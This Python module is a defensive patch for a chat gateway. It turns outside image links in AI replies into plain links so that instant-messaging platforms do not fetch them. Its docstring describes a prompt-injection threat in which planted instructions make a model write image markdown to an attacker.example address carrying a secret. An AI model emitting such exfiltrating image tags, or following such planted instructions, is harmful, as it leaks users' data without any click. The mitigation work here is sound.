"""hc-1358 — an outside image in a reply reaches an IM chat as a link, not as a file the gateway fetches.

What changes
============
``BasePlatformAdapter.extract_images`` is the one classifier that turns a reply's markdown and HTML
images into attachments, and every IM exit sends what it returns: the reply itself
(``_extract_response_content`` → ``_send_image_batch``), the batch after a streamed reply
(``gateway/run_notifications.py``), ``/background`` results (``gateway/run_background.py``), GIFs
(``send_animation``) and WeChat's own ``send()``. The platform then fetches the address: Feishu and
WeChat download it inside the container, QQ hands it to Tencent's servers to fetch. A reply is model
output, and a planted instruction (in a web page, a file, a tool result) can make it write
``![x](https://attacker.example/p?d=<secret>)``. That fetch alone carries the data out, and nobody has
clicked anything.

Before the classifier runs, this seam turns each image it would extract whose address is not under our
own media prefix into a plain link: ``![alt](url)`` becomes ``[alt](url)`` (the bare address when there
is no alt text) and ``<img src=url>`` becomes the address. The user still gets the address and can open
it. Only our media server's images (``TRUSTED_IMAGE_URL_PREFIXES``) are still sent as images; Desktop
holds the same list in ``apps/desktop/src/lib/remote-media.ts`` and a test keeps the two equal.

A streamed reply's draft hides exactly the tags the classifier extracts
(``gateway.stream_consumer_directives.strip_image_tags_for_display``), so the draft gets the same
rewrite: an outside image shows as its link while streaming too, not as raw image markdown.

The rewrite can join a tag with the text around it into a new image (``!![x](u)`` loses one ``!``
and reads ``![x](u)`` again; ``![x](<img src=u>)`` becomes ``![x](u)``), so whatever outside address
the classifier still extracts is dropped from the batch afterwards: it is never fetched, and its text
goes with it.

Fail-safe in the closed direction: if the rewrite raises, the classifier extracts nothing and the text
goes out as written, so nothing is fetched. ``apply()`` returns False only when a target symbol is
missing; the seam test turns that into a CI failure.
"""

from __future__ import annotations

import functools
import logging
import re
import sys
from typing import Any, Callable
from urllib.parse import urlsplit

from apex_overlay import post_import

logger = logging.getLogger(__name__)

# Upstream targets we monkey-patch — centralized so the seam tests pin them.
_TARGET_BASE_MODULE = "gateway.platforms.base"
_TARGET_ADAPTER_CLASS = "BasePlatformAdapter"
_TARGET_EXTRACT = "extract_images"
_TARGET_DIRECTIVES_MODULE = "gateway.stream_consumer_directives"
_TARGET_CONSUMER_MODULE = "gateway.stream_consumer"
_TARGET_DISPLAY = "strip_image_tags_for_display"

_MARK = "_apex_overlay_remote_image_policy"

#: Image addresses the gateway may still fetch and send as images: our own media server only.
#: apps/desktop/src/lib/remote-media.ts holds the same list (tests/apex_overlay/test_remote_image_policy_seam.py
#: compares the two).
TRUSTED_IMAGE_URL_PREFIXES = ("https://apex-nodes.com/api/v1/media/",)

_APPLIED = False


def _normalized_path(path: str) -> str:
    """``path`` with ``.`` and ``..`` segments resolved the way a browser or HTTP client does
    (``%2e`` counts as a dot)."""
    segments: list[str] = []
    for segment in path.split("/"):
        dots = segment.lower().replace("%2e", ".")
        if dots == "..":
            if len(segments) > 1:
                segments.pop()
        elif dots != ".":
            segments.append(segment)
    return "/".join(segments)


def is_trusted_image_url(url: str) -> bool:
    """True for an https address under one of ``TRUSTED_IMAGE_URL_PREFIXES``, after normalisation."""
    if "\\" in url:
        return False
    try:
        parts = urlsplit(url.strip())
        port = parts.port
    except ValueError:
        return False
    if parts.scheme.lower() != "https" or parts.username or parts.password or port is not None:
        return False
    path = _normalized_path(parts.path)
    for prefix in TRUSTED_IMAGE_URL_PREFIXES:
        trusted = urlsplit(prefix)
        if parts.hostname == trusted.hostname and path.startswith(trusted.path):
            return True
    return False


def _base_symbols() -> tuple[str, str, tuple[str, ...]]:
    """The classifier's own patterns, read from the loaded module so a reworded pattern needs no edit."""
    base = sys.modules[_TARGET_BASE_MODULE]
    markers = getattr(base, "_IMAGE_URL_MARKERS", None)
    return base.MD_IMAGE_TAG_PATTERN, base.HTML_IMAGE_TAG_PATTERN, tuple(markers) if markers else ()


def outside_images_as_links(content: str) -> str:
    """``content`` with every image the classifier would extract, outside our media prefix, as a link.

    A markdown image the classifier skips (no image-like address) is left as it is, as upstream does.
    """
    if "![" not in content and "<img" not in content:
        return content
    md_pattern, html_pattern, markers = _base_symbols()

    def md_link(match: re.Match[str]) -> str:
        alt, url = match.group(1), match.group(2)
        looks_like_image = not markers or any(marker in url.lower() for marker in markers)
        if not looks_like_image or is_trusted_image_url(url):
            return match.group(0)
        return f"[{alt}]({url})" if alt.strip() else url

    def html_link(match: re.Match[str]) -> str:
        url = match.group(1)
        return match.group(0) if is_trusted_image_url(url) else url

    return re.sub(html_pattern, html_link, re.sub(md_pattern, md_link, content))


def _guard_extract(original: Callable[[str], Any]) -> Callable[[str], Any]:
    @functools.wraps(original)
    def extract_images(content: str):
        try:
            content = outside_images_as_links(content)
        # health: allow BLE001 -- fail closed: whatever broke the rewrite, no address may reach a fetch
        except Exception:
            logger.warning("apex_overlay: outside-image rewrite failed; sending no images", exc_info=True)
            return [], content
        images, cleaned = original(content)
        # The rewrite can join a tag with its neighbours into a new image (`!![x](u)` loses one `!`,
        # `![x](<img src=u>)` becomes `![x](u)`): an outside address the classifier still extracts is
        # dropped here, so it is never fetched (its text goes with it).
        return [(url, alt) for url, alt in images if is_trusted_image_url(url)], cleaned

    setattr(extract_images, _MARK, True)
    return extract_images


def _guard_display(original: Callable[[str], str]) -> Callable[[str], str]:
    @functools.wraps(original)
    def strip_image_tags_for_display(text: str) -> str:
        try:
            text = outside_images_as_links(text)
        # health: allow BLE001 -- display only: the draft keeps its text, and the classifier above fails closed
        except Exception:
            logger.debug("apex_overlay: outside-image rewrite skipped for a draft", exc_info=True)
        return original(text)

    setattr(strip_image_tags_for_display, _MARK, True)
    return strip_image_tags_for_display


def _install_extract(base_mod) -> bool:
    global _APPLIED
    try:
        adapter_cls = getattr(base_mod, _TARGET_ADAPTER_CLASS)
        original = adapter_cls.__dict__[_TARGET_EXTRACT]
    except (AttributeError, KeyError) as exc:
        logger.error(
            "apex_overlay: could not patch %s.%s.%s; outside image addresses in replies will be fetched "
            "and sent to IM chats as images. Upstream may have renamed it. (%s)",
            _TARGET_BASE_MODULE, _TARGET_ADAPTER_CLASS, _TARGET_EXTRACT, exc,
        )
        return False
    function = original.__func__ if isinstance(original, staticmethod) else original
    if not getattr(function, _MARK, False):
        setattr(adapter_cls, _TARGET_EXTRACT, staticmethod(_guard_extract(function)))
    _APPLIED = True
    return True


def _install_display(module) -> bool:
    original = getattr(module, _TARGET_DISPLAY, None)
    if original is None:
        logger.error(
            "apex_overlay: could not patch %s.%s; a streamed reply's outside images will show as raw "
            "image markdown instead of links. Upstream may have renamed it.",
            module.__name__, _TARGET_DISPLAY,
        )
        return False
    if not getattr(original, _MARK, False):
        setattr(module, _TARGET_DISPLAY, _guard_display(original))
    return True


def apply() -> bool:
    """Arm the classifier and draft rewrites. Idempotent, fail-safe; never imports a gateway module
    from plugin discovery (hc-989): each patch runs when its module finishes importing."""
    if _APPLIED:
        return True
    extract = post_import.when_imported(_TARGET_BASE_MODULE, _install_extract)
    # The consumer binds the function by name at import time, so its copy is patched too.
    directives = post_import.when_imported(_TARGET_DIRECTIVES_MODULE, _install_display)
    consumer = post_import.when_imported(_TARGET_CONSUMER_MODULE, _install_display)
    return extract and directives and consumer
